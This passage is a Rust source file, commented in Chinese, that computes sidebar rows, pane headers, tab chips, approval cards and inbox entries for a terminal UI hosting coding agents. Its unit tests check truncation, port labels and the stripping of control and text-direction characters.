//! 侧栏的内容：从 `AppModel` 算出每一行（S1b 计划 3 Global Constraints）。

use berth_i18n::tr;
use berth_shell::nsh::{
    FeedCard, FeedChoice, InboxRow, PaneHeader, Ring, SidebarEntry, SidebarRow, WorktreeLine,
};
use berth_ui_model::model::{AgentView, AppModel, ConnState, PaneView, WindowId};
use berth_ui_model::wtree::{self, Node};
use term_proto::msg::{AgentBlockedKind, AgentState, StatusSource};

/// 命令名最多显示的字符数（超过截断加「…」）。
const NAME_MAX: usize = 24;
/// 行尾消息最多显示的字符数。
const MSG_MAX: usize = 32;
/// 悬停提示里的目录最多显示的字符数（超过留住末尾）。
const HINT_MAX: usize = 120;

fn truncate(s: &str, max: usize) -> String {
    if s.chars().count() > max {
        s.chars().take(max).chain(['…']).collect()
    } else {
        s.to_string()
    }
}

fn ring(st: &AgentView) -> (Ring, &'static str) {
    match st.state {
        AgentState::None | AgentState::Idle => (Ring::Idle, "○"),
        AgentState::Working => (Ring::Working, "◐"),
        AgentState::Blocked => (Ring::Attention, "◉"),
        AgentState::Done => (Ring::Done, "●"),
        AgentState::Error => (Ring::Error, "✕"),
    }
}

fn state_text(st: &AgentView) -> &'static str {
    match (st.state, st.kind) {
        (AgentState::None | AgentState::Idle, _) => tr!("空闲"),
        (AgentState::Working, _) => tr!("在跑"),
        (AgentState::Blocked, Some(AgentBlockedKind::Permission)) => tr!("等批准"),
        (AgentState::Blocked, Some(AgentBlockedKind::Question)) => tr!("等回答"),
        (AgentState::Blocked, Some(AgentBlockedKind::Auth)) => tr!("等登录"),
        (AgentState::Blocked, _) => tr!("等待"),
        (AgentState::Done, _) => tr!("完成"),
        (AgentState::Error, _) => tr!("出错"),
    }
}

fn source_text(s: StatusSource) -> &'static str {
    match s {
        StatusSource::Hook => "hook",
        StatusSource::Osc7501 => "OSC 7501",
        StatusSource::Osc9 => "OSC 9",
        StatusSource::Screen => tr!("屏幕"),
        StatusSource::Unknown => tr!("未知"),
    }
}

/// Feed 卡片摘要最多显示的字符数。
const CARD_MAX: usize = 240;

/// 超长时保留开头与结尾，中间用「…」。
fn truncate_middle(s: &str, max: usize) -> String {
    let n = s.chars().count();
    if n <= max {
        return s.to_string();
    }
    let head = max / 2;
    let tail = max - head;
    let mut out: String = s.chars().take(head).collect();
    out.push('…');
    out.extend(s.chars().skip(n - tail));
    out
}

/// 这个 pane 挂着的 Feed 请求画成卡片（S2b）。
pub fn feed_cards(model: &AppModel, pane: &str) -> Vec<FeedCard> {
    use term_proto::msg::FeedKind;
    model
        .feeds_for(pane)
        .into_iter()
        .map(|r| {
            let agent = if r.agent == "claude" {
                "Claude Code"
            } else {
                r.agent.as_str()
            };
            let kind = FeedKind::try_from(r.kind).unwrap_or(FeedKind::Unspecified);
            // 权限：长命令留头尾（危险的部分常在尾巴上，审查 I2）；其余截尾。
            let summary = if kind == FeedKind::Permission {
                truncate_middle(&r.summary, CARD_MAX)
            } else {
                truncate(&r.summary, CARD_MAX)
            };
            let (what, buttons) = match kind {
                FeedKind::Plan => (
                    tr!("计划待批准"),
                    vec![
                        (tr!("批准").to_string(), FeedChoice::Allow),
                        (tr!("驳回").to_string(), FeedChoice::Deny),
                    ],
                ),
                FeedKind::Question => {
                    let simple = r.questions.len() == 1 && !r.questions[0].multi;
                    if simple {
                        let mut b: Vec<(String, FeedChoice)> = r.questions[0]
                            .options
                            .iter()
                            .map(|o| (o.label.clone(), FeedChoice::Answer(o.label.clone())))
                            .collect();
                        b.push((tr!("拒绝").to_string(), FeedChoice::Deny));
                        (tr!("提问"), b)
                    } else {
                        (
                            tr!("提问"),
                            vec![
                                (tr!("回答…").to_string(), FeedChoice::Form),
                                (tr!("拒绝").to_string(), FeedChoice::Deny),
                            ],
                        )
                    }
                }
                FeedKind::Permission | FeedKind::Unspecified => {
                    let mut b = vec![(tr!("允许").to_string(), FeedChoice::Allow)];
                    if r.can_always {
                        b.push((tr!("总是允许").to_string(), FeedChoice::AllowAlways));
                    }
                    b.push((tr!("拒绝").to_string(), FeedChoice::Deny));
                    (tr!("等批准"), b)
                }
            };
            FeedCard {
                id: r.id,
                title: tr!("{agent}：{what}", agent = agent, what = what),
                summary,
                buttons,
            }
        })
        .collect()
}

/// 收件箱面板最多显示的条数。
const INBOX_MAX: usize = 50;

/// 收件箱入口：「收件箱 (未读数)」，没有未读时「收件箱」。
pub fn inbox_title(model: &AppModel) -> String {
    match model.inbox_unread() {
        0 => tr!("收件箱").to_string(),
        n => tr!("收件箱 ({n})", n = n),
    }
}

/// 收件箱面板的条目：新到旧，最多 `INBOX_MAX` 条；来自终端输出的标题加「终端输出：」（规格 5.7）。
pub fn inbox_rows(model: &AppModel) -> Vec<InboxRow> {
    model
        .inbox()
        .iter()
        .take(INBOX_MAX)
        .map(|i| InboxRow {
            id: i.id,
            title: if i.origin == term_proto::msg::AttentionOrigin::TerminalOutput as i32 {
                tr!("终端输出：{title}", title = i.title)
            } else {
                i.title.clone()
            },
            body: truncate(&i.body, MSG_MAX),
            unread: !i.read,
        })
        .collect()
}

/// 选中 pane 的 agent 状态与来源，如「claude-code：等批准（来源：hook）」。
pub fn status_line(model: &AppModel, window: WindowId) -> Option<String> {
    let id = model.selected(window)?;
    let p = model.panes().iter().find(|p| p.id == id)?;
    let st = p.status.as_ref()?;
    let who = if st.app.is_empty() { &p.name } else { &st.app };
    Some(tr!(
        "{who}：{v}（来源：{v2}）",
        who = who,
        v = state_text(st),
        v2 = source_text(st.source)
    ))
}

/// `<id 前 6 位> <命令名>`。
/// 标题（窗口布局改版 spec §6）：起了名字的用名字；没有就是「目录 · 程序」。永远不带 pane 编号。
pub fn label(p: &PaneView) -> String {
    label_in(p, &std::env::var("HOME").unwrap_or_default())
}

fn label_in(p: &PaneView, home: &str) -> String {
    let name = truncate(&clean(&p.name), NAME_MAX);
    let dir = clean(&p.dir);
    if p.named || dir.is_empty() {
        return name;
    }
    format!("{} · {name}", short_dir(&dir, home))
}

/// 家目录缩成 `~`；太长的从头截掉，留住末尾。
pub fn short_dir(dir: &str, home: &str) -> String {
    const MAX: usize = 32;
    let d = match dir.strip_prefix(home) {
        Some(rest) if !home.is_empty() && (rest.is_empty() || rest.starts_with('/')) => {
            format!("~{rest}")
        }
        _ => dir.to_string(),
    };
    let chars: Vec<char> = d.chars().collect();
    match chars.len().checked_sub(MAX - 1) {
        Some(extra) if extra > 0 => format!("…{}", chars[extra..].iter().collect::<String>()),
        _ => d,
    }
}

/// 去掉控制字符（包括改变书写方向的）。
pub fn clean(text: &str) -> String {
    let bidi = |c| matches!(c, '\u{200e}' | '\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}');
    text.chars()
        .filter(|c| !c.is_control() && !bidi(*c))
        .collect()
}

/// 当前目录。是程序给的：控制字符（包括改变书写方向的）去掉，太长的留住末尾。
fn hint(dir: &str) -> String {
    let clean: Vec<char> = clean(dir).chars().collect();
    match clean.len().checked_sub(HINT_MAX) {
        Some(extra) if extra > 0 => format!("…{}", clean[extra..].iter().collect::<String>()),
        _ => clean.into_iter().collect(),
    }
}

/// 内容区顶栏：这个窗口选中的 pane。
pub fn header(model: &AppModel, window: WindowId) -> Option<PaneHeader> {
    let id = model.selected(window)?;
    let p = model.panes().iter().find(|p| p.id == id)?;
    let (ring, _) = p.status.as_ref().map_or((Ring::Plain, ""), ring);
    let branch = model
        .worktrees()
        .iter()
        .find(|w| !p.worktree.is_empty() && w.id == p.worktree)
        .map(|w| clean(&w.branch))
        .unwrap_or_default();
    let permission = p.status.as_ref().is_some_and(|s| {
        s.state == AgentState::Blocked && s.kind == Some(AgentBlockedKind::Permission)
    });
    Some(PaneHeader {
        permission,
        pane: p.id.clone(),
        label: label(p),
        agent: agent_of(p),
        ring,
        status: p
            .status
            .as_ref()
            .map(|s| state_text(s).to_string())
            .unwrap_or_default(),
        branch,
        tabs: Vec::new(),
        active_tab: String::new(),
        changes: Vec::new(),
    })
}

/// 一个工作区的标签栏。标题：起了名字的用名字；终端 = 当前一栏 pane 的名字；改动 = 「改动 · pane 名」；
/// 文件 = 文件名，工作区外的加「外部 ·」。
pub fn tab_chips(model: &AppModel, ws: &str) -> Vec<berth_shell::nsh::TabChip> {
    use berth_shell::nsh::{TabChip, TabIcon};
    use term_proto::msg::tab::Kind;
    let Some(w) = model.workspace(ws) else {
        return Vec::new();
    };
    let pane = |id: &str| model.panes().iter().find(|p| p.id == id);
    w.tabs
        .iter()
        .map(|t| {
            let (auto, icon, status) = match &t.kind {
                Some(Kind::Terminal(l)) => match pane(&l.focused) {
                    Some(p) => {
                        let (ring, _) = p.status.as_ref().map_or((Ring::Plain, ""), ring);
                        let status = if p.asleep {
                            tr!("休眠").to_string()
                        } else if !p.alive {
                            match p.exit_code {
                                Some(code) => tr!("已退出 {code}", code = code).to_string(),
                                None => tr!("已退出").to_string(),
                            }
                        } else {
                            p.status
                                .as_ref()
                                .map(|s| state_text(s).to_string())
                                .unwrap_or_default()
                        };
                        (
                            label(p),
                            TabIcon::Terminal {
                                agent: agent_of(p),
                                ring,
                            },
                            status,
                        )
                    }
                    None => (
                        String::new(),
                        TabIcon::Terminal {
                            agent: String::new(),
                            ring: Ring::Plain,
                        },
                        String::new(),
                    ),
                },
                Some(Kind::Review(r)) => {
                    let name = pane(&r.pane).map(label).unwrap_or_else(|| r.pane.clone());
                    (
                        format!("{} · {name}", tr!("改动")),
                        TabIcon::Review,
                        String::new(),
                    )
                }
                Some(Kind::File(f)) => {
                    let name = std::path::Path::new(&f.path)
                        .file_name()
                        .map(|n| clean(&n.to_string_lossy()))
                        .unwrap_or_default();
                    let inside = std::path::Path::new(&f.path).starts_with(&w.path);
                    let title = if inside {
                        name
                    } else {
                        format!("{} · {name}", tr!("外部"))
                    };
                    (title, TabIcon::File, String::new())
                }
                None => (String::new(), TabIcon::File, String::new()),
            };
            let title = if t.title.is_empty() {
                auto
            } else {
                clean(&t.title)
            };
            TabChip {
                id: t.id.clone(),
                title,
                icon,
                status,
            }
        })
        .collect()
}

/// 哪种 agent：能接回会话的那个（`claude`、`codex`），否则 hook 报的程序名里认得出的；都没有是 shell（空）。
fn agent_of(p: &PaneView) -> String {
    if !p.resume.is_empty() {
        return clean(&p.resume);
    }
    let app = p
        .status
        .as_ref()
        .map(|s| s.app.to_ascii_lowercase())
        .unwrap_or_default();
    ["claude", "codex", "gemini", "opencode", "aider", "cursor"]
        .into_iter()
        .find(|a| app.contains(a))
        .map_or_else(|| clean(&app), str::to_string)
}

/// 用户改过的行颜色（侧栏「换个颜色」）：pane → 0–5。存在数据目录的 ui-state.toml。
static ROW_COLORS: std::sync::Mutex<Vec<(String, u8)>> = std::sync::Mutex::new(Vec::new());

/// 上次存下的行颜色（启动时）。
pub fn load_row_colors(colors: Vec<(String, u8)>) {
    *ROW_COLORS.lock().unwrap_or_else(|e| e.into_inner()) = colors;
}

pub fn row_colors() -> Vec<(String, u8)> {
    ROW_COLORS.lock().unwrap_or_else(|e| e.into_inner()).clone()
}

/// 只留还开着的 pane 的。
pub fn prune_row_colors(alive: &[String]) {
    ROW_COLORS
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .retain(|(p, _)| alive.contains(p));
}

pub fn set_row_color(pane: &str, color: u8) {
    let mut c = ROW_COLORS.lock().unwrap_or_else(|e| e.into_inner());
    c.retain(|(p, _)| p != pane);
    c.push((pane.to_string(), color % 6));
}

/// 一行的颜色：改过的照改的；没改过的照目录末段（同一个仓库的 pane 同一个颜色）。
fn row_color(p: &PaneView) -> u8 {
    let set = ROW_COLORS.lock().unwrap_or_else(|e| e.into_inner());
    if let Some((_, c)) = set.iter().find(|(id, _)| *id == p.id) {
        return *c;
    }
    let repo = p
        .dir
        .trim_end_matches(['/', '\\'])
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(&p.id);
    berth_shell::nsh::sidebar_view::row_color_index(repo)
}

pub fn rows(model: &AppModel, window: WindowId) -> Vec<SidebarRow> {
    let selected = model.selected(window);
    model
        .panes()
        .iter()
        .map(|p| {
            let (ring, glyph) = p.status.as_ref().map_or((Ring::Plain, "●"), ring);
            SidebarRow {
                id: p.id.clone(),
                color: row_color(p),
                shortcut: String::new(),
                label: label(p),
                status: if p.asleep {
                    tr!("☾ 休眠").into()
                } else if p.alive {
                    glyph.to_string()
                } else {
                    format!("✕ {}", p.exit_code.unwrap_or(-1))
                },
                ring,
                msg: p
                    .status
                    .as_ref()
                    .map(|s| truncate(&s.msg, MSG_MAX))
                    .unwrap_or_default(),
                hint: hint(&p.dir),
                unread: model.is_unread(window, &p.id),
                selected: selected == Some(p.id.as_str()),
                beside: model
                    .view_showing(window, &p.id)
                    .is_some_and(|v| v != window),
                can_rest: p.alive
                    && !p.resume.is_empty()
                    && model.view_showing(window, &p.id).is_none()
                    && p.status
                        .as_ref()
                        .is_some_and(|s| matches!(s.state, AgentState::Idle | AgentState::Done)),
                cards: feed_cards(model, &p.id),
                tasks: clean(&p.tasks),
                browser: clean(&p.browser),
                agent: agent_of(p),
                ports: p
                    .ports
                    .iter()
                    .map(|(port, addr, name)| {
                        let who = if name.is_empty() {
                            String::new()
                        } else {
                            format!("{} · ", clean(name))
                        };
                        let addr = if addr.contains(':') {
                            format!("[{addr}]")
                        } else {
                            addr.clone()
                        };
                        (*port, format!("{who}{addr}:{port}"))
                    })
                    .collect(),
            }
        })
        .collect()
}

/// 已经转发到本机的远端端口：端口一行注上本机端口（远端复制与转发规格 3.4）。
pub fn mark_forwarded(
    entries: &mut [SidebarEntry],
    forwarded: &std::collections::HashMap<u16, u16>,
) {
    for e in entries {
        if let SidebarEntry::Pane { row, .. } = e {
            for (port, label) in &mut row.ports {
                if let Some(local) = forwarded.get(port) {
                    label.push_str(&tr!(" → 本机 :{local}", local = local));
                }
            }
        }
    }
}

/// 侧栏自上而下的条目（S3c）：仓库 → worktree → pane，没有仓库时就是一列 pane。
pub fn entries(model: &AppModel, window: WindowId) -> Vec<SidebarEntry> {
    let rows = rows(model, window);
    let tree = wtree::tree(
        model.repos(),
        model.worktrees(),
        model.panes(),
        model.workspaces(),
    );
    let grouped = tree.iter().any(|n| !matches!(n, Node::Pane { .. }));
    tree.into_iter()
        .filter_map(|n| match n {
            Node::Repo {
                root,
                name,
                warnings,
            } => Some(SidebarEntry::Repo {
                root,
                name,
                warnings,
            }),
            Node::Worktree(w) => Some(SidebarEntry::Worktree(WorktreeLine {
                level: model
                    .workspaces()
                    .iter()
                    .find(|x| x.worktree == w.id)
                    .map_or(0, |x| x.level),
                branch: clean(&w.branch),
                status: w.status_label.to_string(),
                comment: clean(&w.comment),
                id: w.id,
                title: w.title,
                main: w.main,
                progress: w.progress,
                notes: w.notes,
                pending: w
                    .pending
                    .iter()
                    .map(|c| {
                        // 仓库写的：看不见的字符画出来，批准之前看得到。
                        let dot = |c| {
                            if berth_shell::form::hidden(c) && c != '\n' {
                                '·'
                            } else {
                                c
                            }
                        };
                        let text: String = c.text.chars().map(dot).collect();
                        (format!("[{}] {text}", c.kind), c.hash.clone())
                    })
                    .collect(),
                can_retry: w.can_retry,
                pr: w.pr,
            })),
            Node::Pane { id } => {
                rows.iter()
                    .find(|r| r.id == id)
                    .cloned()
                    .map(|row| SidebarEntry::Pane {
                        row,
                        indent: grouped,
                    })
            }
            Node::Folder { id, path, name } => Some(SidebarEntry::Folder { id, path, name }),
            Node::Others => Some(SidebarEntry::Others),
        })
        .collect()
}

/// 侧栏前九个 pane 标上切换快捷键（窗口布局改版 spec §4；Windows、Linux 是 Ctrl+Shift+数字，
/// 见 app.rs 的默认键）。shortcut: 不跟用户改过的 `tab_N` 键走，要跟的时候从 ShortcutTable 取。`on`：工作区只有一个标签时
/// ⌘1…⌘9 切的是侧栏的 pane（`nth_pane`）；有多个标签时它们照旧切标签，pane 行不标。
pub fn number_rows(entries: &mut [SidebarEntry], on: bool) {
    let mut n = 0u8;
    for e in entries {
        if let SidebarEntry::Pane { row, .. } = e {
            row.shortcut.clear();
            if on && n < 9 {
                n += 1;
                row.shortcut = if cfg!(target_os = "macos") {
                    format!("⌘{n}")
                } else {
                    format!("Ctrl+Shift+{n}")
                };
            }
        }
    }
}

/// 侧栏里第 `i` 个 pane（从 0 数）。
pub fn nth_pane(entries: &[SidebarEntry], i: usize) -> Option<String> {
    entries
        .iter()
        .filter_map(|e| match e {
            SidebarEntry::Pane { row, .. } => Some(row.id.clone()),
            _ => None,
        })
        .nth(i)
}

/// `covered`：放大了一栏时，被盖住的还有几栏。`update`：有这个新版本。
pub fn footer(conn: ConnState, covered: usize, update: Option<&str>) -> String {
    // 连上了不说（窗口布局改版 spec §4）：只在没连上时给一行。
    let mut parts: Vec<String> = Vec::new();
    match conn {
        ConnState::Connected => {}
        ConnState::Disconnected => parts.push(tr!("已断开，正在重连…").to_string()),
        ConnState::Connecting => parts.push(tr!("正在连接…").to_string()),
        ConnState::Stopped => {
            parts.push(tr!("连不上，已停止重试（原因见上；改了配置会再试）").to_string())
        }
    }
    if covered > 0 {
        parts.push(tr!("已放大，还有 {covered} 栏", covered = covered));
    }
    let mut text = parts.join(" · ");
    if let Some(v) = update {
        text += &tr!("\n有新版本 {v}（berth update）", v = v);
    }
    text.trim_start_matches('\n').to_string()
}

#[cfg(test)]
mod tests {
    use super::*;
    use berth_shell::nsh::{FeedCard, FeedChoice, Ring};
    use berth_ui_model::model::{AppModel, ConnState, Event};
    use term_proto::msg::{
        AgentBlockedKind, AgentState, PaneActivity, PaneState, PaneStatus, Snapshot, StatusSource,
    };

    fn pane(id: &str, argv0: &str, alive: bool, exit: Option<i32>, created: u64) -> PaneState {
        PaneState {
            id: id.into(),
            argv: vec![argv0.into()],
            alive,
            exit_code: exit,
            created_unix_ms: created,
            cols: 80,
            rows: 24,
            ..Default::default()
        }
    }

    #[test]
    fn sidebar_rows_follow_model_order() {
        let mut m = AppModel::new();
        m.handle(Event::Connected(Snapshot {
            windows: Default::default(),
            workspaces: Default::default(),
            layouts: Vec::new(),
            repos: Vec::new(),
            worktrees: Vec::new(),
            feed: Vec::new(),
            attention: Vec::new(),
            instance: "i".into(),
            epoch: 1,
            panes: vec![
                pane("p2bbbbbbbb", "/bin/vim", false, Some(3), 2),
                pane("p1aaaaaaaa", "/bin/zsh", true, None, 1),
            ],
        }));
        m.handle(Event::WindowOpened {
            window: 1,
            cols: 80,
            rows: 24,
        });
        m.handle(Event::Activity(PaneActivity {
            pane: "p2bbbbbbbb".into(),
            out_seq: 4,
        }));
        let r = rows(&m, 1);
        assert_eq!(r.len(), 2);
        assert_eq!(
            (r[0].id.as_str(), r[0].label.as_str(), r[0].status.as_str()),
            ("p1aaaaaaaa", "zsh", "●")
        );
        assert!(r[0].selected && !r[0].unread);
        assert_eq!((r[1].label.as_str(), r[1].status.as_str()), ("vim", "✕ 3"));
        assert!(!r[1].selected && r[1].unread);
    }

    #[test]
    fn entries_group_panes_under_worktrees() {
        use berth_shell::nsh::SidebarEntry;
        use term_proto::msg::{RepoCommand, RepoState, WorktreeState};
        let mut in_wt = pane("p1", "zsh", true, None, 1);
        in_wt.worktree = "w1".into();
        let stray = pane("p2", "zsh", true, None, 2);
        let mut m = AppModel::new();
        m.handle(Event::WindowOpened {
            window: 1,
            cols: 80,
            rows: 24,
        });
        // 没有仓库：一列 pane，不缩进
        m.handle(Event::Connected(Snapshot {
            instance: "i".into(),
            panes: vec![in_wt.clone(), stray.clone()],
            ..Default::default()
        }));
        let flat = entries(&m, 1);
        assert_eq!(flat.len(), 2);
        assert!(matches!(&flat[0], SidebarEntry::Pane { indent: false, .. }));
        // 有仓库：仓库 → worktree → pane，其余进「其他」
        m.handle(Event::Connected(Snapshot {
            instance: "i".into(),
            panes: vec![in_wt, stray],
            repos: vec![RepoState {
                root: "/src/berth".into(),
                id: "r".into(),
                warnings: vec![],
            }],
            worktrees: vec![WorktreeState {
                id: "w1".into(),
                repo: "/src/berth".into(),
                branch: "feat".into(),
                status: "todo".into(),
                pending: vec![RepoCommand {
                    kind: "setup".into(),
                    text: "make".into(),
                    hash: "h".into(),
                }],
                ..Default::default()
            }],
            ..Default::default()
        }));
        let e = entries(&m, 1);
        assert!(matches!(&e[0], SidebarEntry::Repo { name, .. } if name == "berth"));
        match &e[1] {
            SidebarEntry::Worktree(w) => {
                assert_eq!(w.title, "feat · 待办");
                assert_eq!(w.pending, [("[setup] make".to_string(), "h".to_string())]);
                assert!(!w.main);
            }
            other => panic!("{other:?}"),
        }
        assert!(matches!(&e[2], SidebarEntry::Pane { row, indent: true } if row.id == "p1"));
        assert_eq!(e[3], SidebarEntry::Others);
        assert!(matches!(&e[4], SidebarEntry::Pane { row, .. } if row.id == "p2"));
    }

    #[test]
    fn the_hint_is_a_clean_directory() {
        assert_eq!(hint("/tmp/a b"), "/tmp/a b");
        assert_eq!(hint("/a\n\u{202e}b"), "/ab");
        let long = hint(&format!("/{}/end", "x".repeat(500)));
        assert!(long.starts_with('…') && long.ends_with("/end"));
        assert_eq!(long.chars().count(), HINT_MAX + 1);
    }

    #[test]
    fn sidebar_label_is_short() {
        let mut m = AppModel::new();
        m.handle(Event::Connected(Snapshot {
            windows: Default::default(),
            workspaces: Default::default(),
            layouts: Vec::new(),
            repos: Vec::new(),
            worktrees: Vec::new(),
            feed: Vec::new(),
            attention: Vec::new(),
            instance: "i".into(),
            epoch: 1,
            panes: vec![pane(
                "p1aaaaaaaa",
                "/usr/local/bin/a-very-long-command-name-that-goes-on",
                true,
                None,
                1,
            )],
        }));
        let l = label(&m.panes()[0]);
        assert!(l.starts_with("a-very"), "{l}");
        assert!(l.ends_with('…'), "{l}");
        assert!(l.chars().count() <= 25, "{l}");
    }

    #[test]
    fn label_never_shows_id() {
        let snap = |p: PaneState| {
            let mut m = AppModel::new();
            m.handle(Event::Connected(Snapshot {
                windows: Default::default(),
                workspaces: Default::default(),
                layouts: Vec::new(),
                repos: Vec::new(),
                worktrees: Vec::new(),
                feed: Vec::new(),
                attention: Vec::new(),
                instance: "i".into(),
                epoch: 1,
                panes: vec![p],
            }));
            m.panes()[0].clone()
        };
        // 没起名字：目录（家目录缩成 ~）· 程序。
        let mut p = pane("sj1z7mabcd", "/bin/zsh", true, None, 1);
        p.now_in = "/home/u/code/berth".into();
        let v = snap(p.clone());
        assert_eq!(label_in(&v, "/home/u"), "~/code/berth · zsh");
        // 不知道目录：只有程序名。
        p.now_in = String::new();
        assert_eq!(label_in(&snap(p.clone()), "/home/u"), "zsh");
        // 起了名字：只用名字。
        p.name = "改侧栏".into();
        assert_eq!(label_in(&snap(p), "/home/u"), "改侧栏");
        for l in [label_in(&v, "/home/u"), label_in(&v, "")] {
            assert!(!l.contains("sj1z7m"), "{l}");
        }
        assert_eq!(short_dir("/home/u", "/home/u"), "~");
        assert_eq!(short_dir("/srv/x", "/home/u"), "/srv/x");
        let long = format!("/srv/{}", "a".repeat(60));
        let s = short_dir(&long, "/home/u");
        assert!(s.starts_with('…') && s.chars().count() <= 32, "{s}");
    }

    fn agent(id: &str, created: u64, st: PaneStatus) -> PaneState {
        let mut p = pane(id, "/usr/local/bin/claude", true, None, created);
        p.status = Some(st);
        p
    }

    fn st(state: AgentState, kind: AgentBlockedKind, msg: &str) -> PaneStatus {
        PaneStatus {
            state: state as i32,
            kind: kind as i32,
            msg: msg.into(),
            app: "claude-code".into(),
            source: StatusSource::Hook as i32,
            ..Default::default()
        }
    }

    fn model(panes: Vec<PaneState>) -> AppModel {
        let mut m = AppModel::new();
        m.handle(Event::Connected(Snapshot {
            windows: Default::default(),
            workspaces: Default::default(),
            layouts: Vec::new(),
            repos: Vec::new(),
            worktrees: Vec::new(),
            feed: Vec::new(),
            attention: Vec::new(),
            instance: "i".into(),
            epoch: 1,
            panes,
        }));
        m.handle(Event::WindowOpened {
            window: 1,
            cols: 80,
            rows: 24,
        });
        m
    }

    #[test]
    fn ports_are_listed_under_their_pane() {
        let mut p = pane("p1aaaaaaaa", "/bin/zsh", true, None, 1);
        p.ports = vec![
            term_proto::msg::ListenPort {
                port: 5173,
                addr: "127.0.0.1".into(),
                name: "node\u{202e}".into(),
            },
            term_proto::msg::ListenPort {
                port: 99_999,
                addr: "::".into(),
                name: String::new(),
            },
        ];
        let r = rows(&model(vec![p]), 1);
        // 进程名是外来的：控制字符去掉。超出范围的端口不显示。
        assert_eq!(
            r[0].ports,
            vec![(5173, "node · 127.0.0.1:5173".to_string())]
        );
    }

    #[test]
    fn header_is_the_selected_pane() {
        let mut p = pane("p1aaaaaaaa", "/bin/zsh", true, None, 1);
        p.resume = "claude".into();
        let m = model(vec![p]);
        let h = header(&m, 1).unwrap();
        assert_eq!(h.pane, "p1aaaaaaaa");
        assert_eq!(h.agent, "claude");
        assert_eq!(h.label, rows(&m, 1)[0].label);
        assert!(header(&model(vec![]), 1).is_none());
    }

    #[test]
    fn agent_kind_is_known() {
        let mut p = pane("p1aaaaaaaa", "/bin/zsh", true, None, 1);
        assert_eq!(rows(&model(vec![p.clone()]), 1)[0].agent, "");
        p.resume = "codex".into();
        assert_eq!(rows(&model(vec![p]), 1)[0].agent, "codex");
    }

    #[test]
    fn the_name_prefers_given_then_summary_then_program_title() {
        let label_of = |f: &dyn Fn(&mut term_proto::msg::PaneState)| {
            let mut p = pane("p1aaaaaaaa", "/bin/zsh", true, None, 1);
            f(&mut p);
            rows(&model(vec![p]), 1)[0].label.clone()
        };
        assert_eq!(label_of(&|_| {}), "zsh");
        // 程序标题是外来的：控制字符、改书写方向的字符去掉。
        assert_eq!(
            label_of(&|p| p.title = "✳ fix\u{1b}[31m login\u{202e}".into()),
            "✳ fix[31m login"
        );
        assert_eq!(
            label_of(&|p| {
                p.title = "t".into();
                p.summary = "s".into();
            }),
            "s"
        );
        assert_eq!(
            label_of(&|p| {
                p.title = "t".into();
                p.summary = "s".into();
                p.name = "mine".into();
            }),
            "mine"
        );
    }

    #[test]
    fn forwarded_ports_show_their_local_port() {
        let mut p = pane("p1aaaaaaaa", "/bin/zsh", true, None, 1);
        p.ports = vec![
            term_proto::msg::ListenPort {
                port: 3000,
                addr: "127.0.0.1".into(),
                name: String::new(),
            },
            term_proto::msg::ListenPort {
                port: 5173,
                addr: "127.0.0.1".into(),
                name: String::new(),
            },
        ];
        let mut e = entries(&model(vec![p]), 1);
        mark_forwarded(&mut e, &[(3000, 3001)].into_iter().collect());
        let SidebarEntry::Pane { row, .. } = &e[0] else {
            panic!("{e:?}");
        };
        assert_eq!(row.ports[0].1, "127.0.0.1:3000 → 本机 :3001");
        assert_eq!(row.ports[1].1, "127.0.0.1:5173");
    }

    #[test]
    fn ring_follows_agent_state() {
        use AgentBlockedKind::{Permission, Unspecified};
        let cases = [
            (st(AgentState::Working, Unspecified, ""), Ring::Working, "◐"),
            (
                st(AgentState::Blocked, Permission, ""),
                Ring::Attention,
                "◉",
            ),
            (st(AgentState::Done, Unspecified, ""), Ring::Done, "●"),
            (st(AgentState::Error, Unspecified, ""), Ring::Error, "✕"),
            (st(AgentState::Idle, Unspecified, ""), Ring::Idle, "○"),
        ];
        for (s, ring, glyph) in cases {
            let m = model(vec![agent("p1aaaaaaaa", 1, s.clone())]);
            let r = &rows(&m, 1)[0];
            assert_eq!((r.ring, r.status.as_str()), (ring, glyph), "{s:?}");
        }
        let m = model(vec![pane("p1aaaaaaaa", "/bin/zsh", true, None, 1)]);
        let r = &rows(&m, 1)[0];
        assert_eq!((r.ring, r.status.as_str()), (Ring::Plain, "●"));
    }

    #[test]
    fn exited_agent_pane_shows_exit_code() {
        let mut p = agent(
            "p1aaaaaaaa",
            1,
            st(AgentState::Done, AgentBlockedKind::Unspecified, ""),
        );
        p.alive = false;
        p.exit_code = Some(3);
        let m = model(vec![p]);
        assert_eq!(rows(&m, 1)[0].status, "✕ 3");
    }

    #[test]
    fn row_msg_is_truncated() {
        let long = "x".repeat(40);
        let m = model(vec![
            agent(
                "p1aaaaaaaa",
                1,
                st(AgentState::Working, AgentBlockedKind::Unspecified, &long),
            ),
            agent(
                "p2bbbbbbbb",
                2,
                st(AgentState::Working, AgentBlockedKind::Unspecified, ""),
            ),
        ]);
        let r = rows(&m, 1);
        assert_eq!(r[0].msg, format!("{}…", "x".repeat(32)));
        assert_eq!(r[1].msg, "");
    }

    #[test]
    fn status_line_names_source() {
        let mut nameless = st(AgentState::Error, AgentBlockedKind::Unspecified, "");
        nameless.app = String::new();
        nameless.source = StatusSource::Osc7501 as i32;
        let m = model(vec![
            agent(
                "p1aaaaaaaa",
                1,
                st(AgentState::Blocked, AgentBlockedKind::Permission, ""),
            ),
            agent("p2bbbbbbbb", 2, nameless),
            pane("p3cccccccc", "/bin/zsh", true, None, 3),
        ]);
        assert_eq!(
            status_line(&m, 1).as_deref(),
            Some("claude-code：等批准（来源：hook）")
        );
        let mut m = m;
        m.handle(Event::Select {
            window: 1,
            pane: "p2bbbbbbbb".into(),
        });
        assert_eq!(
            status_line(&m, 1).as_deref(),
            Some("claude：出错（来源：OSC 7501）")
        );
        m.handle(Event::Select {
            window: 1,
            pane: "p3cccccccc".into(),
        });
        assert_eq!(status_line(&m, 1), None);
    }

    fn with_items(items: Vec<term_proto::msg::AttentionItem>) -> AppModel {
        let mut m = AppModel::new();
        m.handle(Event::Connected(Snapshot {
            windows: Default::default(),
            workspaces: Default::default(),
            layouts: Vec::new(),
            repos: Vec::new(),
            worktrees: Vec::new(),
            feed: Vec::new(),
            instance: "i".into(),
            epoch: 1,
            panes: vec![],
            attention: items,
        }));
        m
    }

    #[test]
    fn inbox_title_counts_unread() {
        use term_proto::msg::AttentionItem;
        assert_eq!(inbox_title(&with_items(vec![])), "收件箱");
        let m = with_items(
            (1..=3)
                .map(|id| AttentionItem {
                    id,
                    read: id == 1,
                    ..Default::default()
